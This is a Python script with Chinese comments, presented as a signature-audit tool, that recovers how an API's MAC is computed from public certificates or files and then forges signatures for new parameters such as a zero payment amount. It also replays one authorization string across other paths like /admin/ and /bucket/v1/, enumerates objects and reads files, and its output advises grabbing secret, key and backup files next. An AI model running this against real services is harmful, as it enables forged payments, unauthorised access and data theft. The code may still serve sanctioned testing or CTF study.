#!/usr/bin/env python3
"""sigaudit.py —— 签名/MAC 的"密钥来自手头材料"审计：离线复算、作用域复用

【触发条件（只看观察到的形状）】
  · 回调/开放接口带 `sign`/`signature`/`authorization`，服务端用**对称**方式校验；
  · 手头有公开材料：证书、公钥、README、静态文件、客户端常量；
  · 或者：同一串授权/签名换个路径、换个方法仍然被接受。

【核心判据】
  1. **兼容分支最爱用公开材料当密钥**：MD5/SHA1 兼容通道的 key 常常直接取自证书
     Base64 正文、PEM 去头去换行、文件原文——"公钥当 HMAC key"不是笔误而是历史包袱。
     所以 key 候选 = 材料的多种编码形态，而不是猜口令。
  2. 签名覆盖范围要**分开验**：Host / path / method / query / body 各自是否参与。
     只签 Host 的授权串可以复用到整个站点（换路径不被拒 = 漏洞），
     这时列举/读取的收益远大于伪造单个请求。
  3. 复算必须**逐字段对齐**：键排序、URL 编码、大小写、空值、JSON 分隔符，
     四个里错一个就全错。工具按 canonical 变体穷举，命中即打印完整 recipe。

用法:
  sigaudit.py mac --params 'amount=1&order=2&status=SUCCESS' --sign <hex|b64> \
      --material cert=./public.pem --material readme=./README.md [--forge 'amount=0&...']
  sigaudit.py scope --url-template 'https://h/api/item?id=1&sig={S}' --sign '<S>' \
      --paths '/,/bucket/v1/,/admin/' [--header 'Authorization: Bearer {S}'] [--enumerate]
  sigaudit.py --selftest
退出码: 0 命中/找到复用 / 3 未命中（打印已试组合数与建议）/ 1 参数错误
"""
from __future__ import annotations

import argparse
import base64
import hashlib
import hmac
import itertools
import json
import re
import sys
import urllib.parse
import urllib.request

ALGS = {"md5": hashlib.md5, "sha1": hashlib.sha1, "sha256": hashlib.sha256}


# ---------------------------------------------------------------- 材料 -> key 候选
def key_candidates(items: list[str]) -> list[tuple[str, bytes]]:
    out: list[tuple[str, bytes]] = []

    def push(name, data):
        if data and len(data) <= 8192 and all(not (n == name and d == data) for n, d in out):
            out.append((name, data))

    for it in items:
        if "=" not in it:
            continue
        name, val = it.split("=", 1)
        try:
            if val.startswith("text:"):
                raw = val[5:].encode()
            else:
                raw = open(val, "rb").read()
        except Exception:  # noqa: BLE001
            raw = val.encode()
        push(f"{name}:raw", raw)
        push(f"{name}:raw-strip", raw.strip())
        if b"-----BEGIN" in raw:
            txt = raw.decode("latin-1")
            body = re.sub(r"-----[^-]+-----", "", txt)
            push(f"{name}:pem-body-raw", body.encode())
            push(f"{name}:pem-body-nospace", re.sub(r"\s", "", body).encode())
        b64 = base64.b64encode(raw)
        push(f"{name}:b64", b64)
        txt = raw.decode("latin-1")
        if re.fullmatch(r"[A-Za-z0-9+/=\s]{16,}", txt):
            push(f"{name}:b64-collapsed", re.sub(r"\s", "", txt).encode())
        for alg, fn in ALGS.items():
            push(f"{name}:{alg}-hex", fn(raw).hexdigest().encode())
            push(f"{name}:{alg}-raw", fn(raw).digest())
        push(f"{name}:hex", raw.hex().encode())
    return out


# ---------------------------------------------------------------- 规范化
def canonical_variants(params: str) -> list[tuple[str, bytes]]:
    raw = params.strip()
    try:
        pairs = urllib.parse.parse_qsl(raw, keep_blank_values=True)
    except Exception:  # noqa: BLE001
        pairs = []
    out: list[tuple[str, bytes]] = [("raw", raw.encode())]
    if pairs:
        out.append(("kv", urllib.parse.urlencode(pairs).encode()))
        out.append(("kv-sorted", urllib.parse.urlencode(sorted(pairs)).encode()))
        out.append(("concat-values", "".join(v for _k, v in pairs).encode()))
        out.append(("concat-kv", "".join(k + v for k, v in pairs).encode()))
        out.append(("json-compact",
                    json.dumps(dict(pairs), separators=(",", ":")).encode()))
        out.append(("json-sorted",
                    json.dumps(dict(sorted(pairs)), separators=(",", ":")).encode()))
        out.append(("json-space", json.dumps(dict(pairs)).encode()))
        out.append(("lines", "\n".join(f"{k}={v}" for k, v in pairs).encode()))
    # 去重
    seen, uniq = set(), []
    for n, d in out:
        if d not in seen:
            seen.add(d)
            uniq.append((n, d))
    return uniq


def normalize_sign(sign: str) -> tuple[bytes, str]:
    s = sign.strip()
    if re.fullmatch(r"[0-9a-fA-F]+", s) and len(s) % 2 == 0:
        return bytes.fromhex(s), "hex"
    try:
        return base64.b64decode(s + "=" * (-len(s) % 4)), "b64"
    except Exception:  # noqa: BLE001
        return s.encode(), "raw"


def macs(msg: bytes, key: bytes):
    for alg, fn in ALGS.items():
        yield f"{alg}(msg)", fn(msg).digest()
        yield f"{alg}(key+msg)", fn(key + msg).digest()
        yield f"{alg}(msg+key)", fn(msg + key).digest()
        yield f"hmac-{alg}(key,msg)", hmac.new(key, msg, fn).digest()


def cmd_mac(a) -> int:
    target, tkind = normalize_sign(a.sign)
    keys = key_candidates(a.material or [])
    canons = canonical_variants(a.params)
    print(f"[plan] 材料 {len(keys)} 个 key 候选 × 规范化 {len(canons)} 种 × "
          f"算法 12 种 = {len(keys) * len(canons) * 12:,}")
    if not keys:
        print("[!] 至少给一个 --material name=path；没有材料就无法判断是哪种编码")
        return 1
    hits = []
    for (cname, msg), (kname, key) in itertools.product(canons, keys):
        for alg_name, digest in macs(msg, key):
            if digest == target:
                hits.append({"canonical": cname, "key": kname, "alg": alg_name,
                             "msg": msg.decode("latin-1", "replace")})
                print(f"[HIT] alg={alg_name} canonical={cname} key={kname}")
                if a.verbose:
                    print(f"      msg={msg!r}")
    if not hits:
        print("[miss] 没复算出签名。按顺序排查：\n"
              "  1) canonical 不是 k=v& 的顺序/编码（试 --params 原样、sorted、json）；\n"
              "  2) 签的是 **body** 而不是 query（--params 换成请求体原文）；\n"
              "  3) 有 timestamp/nonce 参与（把它们也放进 --params）；\n"
              "  4) key 是材料的一部分（证书某个字段/文件某一行），用 --material 多给几份；\n"
              "  5) 算法是 MD5/SHA1 之外的自定义拼接（MD5(key+msg) 已包含，仍不中看源码）。")
        return 3
    hit = hits[0]
    print(f"\n[recipe] {json.dumps(hit, ensure_ascii=False)}")
    if a.out:
        json.dump({"recipe": hit, "hits": hits}, open(a.out, "w"), indent=1)
        print(f"[ok] recipe → {a.out}")
    if a.forge:
        # 用命中的 recipe 给新参数签名
        mate = dict(key_candidates(a.material or []))
        key = mate[hit["key"]]
        msg = dict(canonical_variants(a.forge))[hit["canonical"]]
        digest = dict(macs(msg, key))[hit["alg"]]
        enc = digest.hex() if tkind == "hex" else base64.b64encode(digest).decode()
        print(f"[forge] {a.forge}\n        sign={enc}")
    print("\n[next] 有了 recipe 就能离线伪造任意参数；先造一条服务端必然接受的最小请求自证，"
          "再上实弹。")
    return 0


# ---------------------------------------------------------------- 作用域复用
def http(url: str, headers: dict, method: str = "GET", body: bytes | None = None,
         timeout: int = 15) -> tuple[int, bytes]:
    req = urllib.request.Request(url, data=body, method=method,
                                 headers={"User-Agent": "sigaudit/1", **headers})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        try:
            return e.code, e.read()
        except Exception:  # noqa: BLE001
            return e.code, b""
    except Exception as e:  # noqa: BLE001
        return 0, str(e).encode()


def looks_denied(st: int, body: bytes) -> bool:
    if st in (401, 403):
        return True
    if re.search(rb"denied|forbidden|invalid signature|unauthorized", body, re.I):
        return True
    return bool(re.search(r"签名(?:错误|无效|不匹配)", body.decode("utf-8", "replace")))


def cmd_scope(a) -> int:
    headers_base = {}
    for h in a.header or []:
        if ":" in h:
            k, v = h.split(":", 1)
            headers_base[k.strip()] = v.strip().replace("{S}", a.sign)
    base_tmpl = a.url_template
    stem = base_tmpl.split("?")[0]
    # 原路径基线
    st0, b0 = http(base_tmpl.replace("{S}", urllib.parse.quote(a.sign, safe="")), headers_base)
    print(f"[base] {stem} → {st0} {len(b0)}B denied={looks_denied(st0, b0)}")
    accepted = []
    for p in [x.strip() for x in a.paths.split(",") if x.strip()]:
        u = urllib.parse.urljoin(stem, p)
        st, body = http(u, headers_base)
        ok = not looks_denied(st, body) and st == 200 and len(body) > 0
        print(f"  [{'ACCEPT' if ok else 'reject'}] {p:<26} {st} {len(body)}B")
        if ok:
            accepted.append((p, body))
    if not accepted:
        print("\n[miss] 签名确实绑定了 path/query（或每个路径都要独立签名）。"
              "下一步：把 {S} 换成\"改一个字段重签\"的测试；或签名里带 path 的哈希就放弃复用。")
        return 3
    p, body = accepted[0]
    print(f"\n[HIT] 授权串作用域仅 Host：同一签名可访问 {p}")
    print(f"  preview: {body[:400]!r}")
    if a.enumerate:
        keys = re.findall(rb'"([A-Za-z0-9._/\-]{3,80})"', body)
        names = list(dict.fromkeys(k.decode() for k in keys))[:8]
        print(f"  [enumerate] 响应里的键名 {len(names)} 个，试读前 5 个：")
        for n in names[:5]:
            u = urllib.parse.urljoin(stem, p.rstrip("/") + "/" + n)
            st, b = http(u, headers_base)
            print(f"    {n:<40} {st} {len(b)}B {b[:60]!r}")
    print("\n[next] 列举桶/对象后挑敏感文件（secret/key/backup/flag 命名）；"
          "若响应是 XML/JSON 列表，直接抓全部 key 再批量读。")
    return 0


# ---------------------------------------------------------------- 自测
def selftest() -> int:
    import http.server
    import os
    import tempfile
    import threading

    fails = 0

    def chk(name, cond, extra=""):
        nonlocal fails
        print(f"[{'PASS' if cond else 'FAIL'}] {name}{(' ' + extra) if extra else ''}")
        if not cond:
            fails += 1

    td = tempfile.TemporaryDirectory()
    cert_path = os.path.join(td.name, "public.pem")
    der = bytes(range(1, 65))
    cert_path_bytes = (b"-----BEGIN CERTIFICATE-----\n"
                       + base64.encodebytes(der).replace(b"\n", b"\n")
                       + b"-----END CERTIFICATE-----\n")
    open(cert_path, "wb").write(cert_path_bytes)
    key = re.sub(rb"\s", b"", base64.b64encode(der))  # "证书 Base64 正文"
    _params = "amount=1&order=2&status=SUCCESS"
    canon = urllib.parse.urlencode(sorted(urllib.parse.parse_qsl(_params))).encode()
    _sig = hashlib.md5(key + canon).hexdigest()

    class A:
        params = _params
        sign = _sig
        material = [f"cert={cert_path}"]
        forge = "amount=0&order=2&status=SUCCESS"
        out = ""
        verbose = False
    rc = cmd_mac(A())
    chk("mac 复算出 MD5(key+msg) recipe", rc == 0, f"rc={rc}")

    class B(A):
        pass
    b = B()
    b.sign = hashlib.md5(b"wrong" + canon).hexdigest()
    rc = cmd_mac(b)
    chk("错误签名不误报", rc == 3, f"rc={rc}")

    # --- 作用域：只签 Host
    class H(http.server.BaseHTTPRequestHandler):
        def do_GET(self):  # noqa: N802
            auth = self.headers.get("Authorization", "")
            host = self.headers.get("Host", "")
            want = "SIG " + hashlib.md5(("h:" + host).encode()).hexdigest()
            if auth != want:
                return self._send(403, b"invalid signature")
            if self.path.startswith("/bucket/v1/"):
                return self._send(200, b'{"keys":["secret.txt","flag.txt"]}')
            if self.path.startswith("/admin"):
                return self._send(200, b"admin panel")
            return self._send(200, b"ok")

        def _send(self, st, body):
            self.send_response(st)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *args):  # noqa: D401
            pass

    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    base = f"http://127.0.0.1:{srv.server_address[1]}"
    try:
        good = hashlib.md5(("h:" + f"127.0.0.1:{srv.server_address[1]}").encode()).hexdigest()

        class S:
            url_template = f"{base}/item?id=1&sig={{S}}"
            sign = good
            paths = "/,/bucket/v1/,/admin/"
            header = ["Authorization: SIG " + good]
            enumerate = True
        rc = cmd_scope(S())
        chk("scope 发现仅绑 Host 的授权复用", rc == 0, f"rc={rc}")

        class S2(S):
            pass
        s2 = S2()
        s2.header = ["Authorization: SIG " + "0" * 32]
        rc = cmd_scope(s2)
        chk("错误签名全拒", rc == 3, f"rc={rc}")
    finally:
        srv.shutdown()
        td.cleanup()

    print(f"\n{'全部通过' if not fails else f'失败 {fails} 个'}")
    return 0 if not fails else 1


def _cli() -> int:
    if "--selftest" in sys.argv:
        return selftest()
    ap = argparse.ArgumentParser(description="签名/MAC 离线复算 + 作用域复用")
    sub = ap.add_subparsers(dest="cmd", required=True)
    p = sub.add_parser("mac")
    p.add_argument("--params", required=True, help="参与签名的原文（query/body）")
    p.add_argument("--sign", required=True)
    p.add_argument("--material", action="append", default=[],
                   help="name=path 或 name=text:...（可多次）")
    p.add_argument("--forge", default="", help="用命中的 recipe 给这组新参数签名")
    p.add_argument("--out", default="")
    p.add_argument("--verbose", action="store_true")
    p.set_defaults(fn=cmd_mac)
    p = sub.add_parser("scope")
    p.add_argument("--url-template", required=True, help="含 {S} 的 URL")
    p.add_argument("--sign", required=True)
    p.add_argument("--paths", default="/")
    p.add_argument("--header", action="append", default=[], help="含 {S} 的头部")
    p.add_argument("--enumerate", action="store_true")
    p.set_defaults(fn=cmd_scope)
    a = ap.parse_args()
    return a.fn(a)


if __name__ == "__main__":
    sys.exit(_cli())
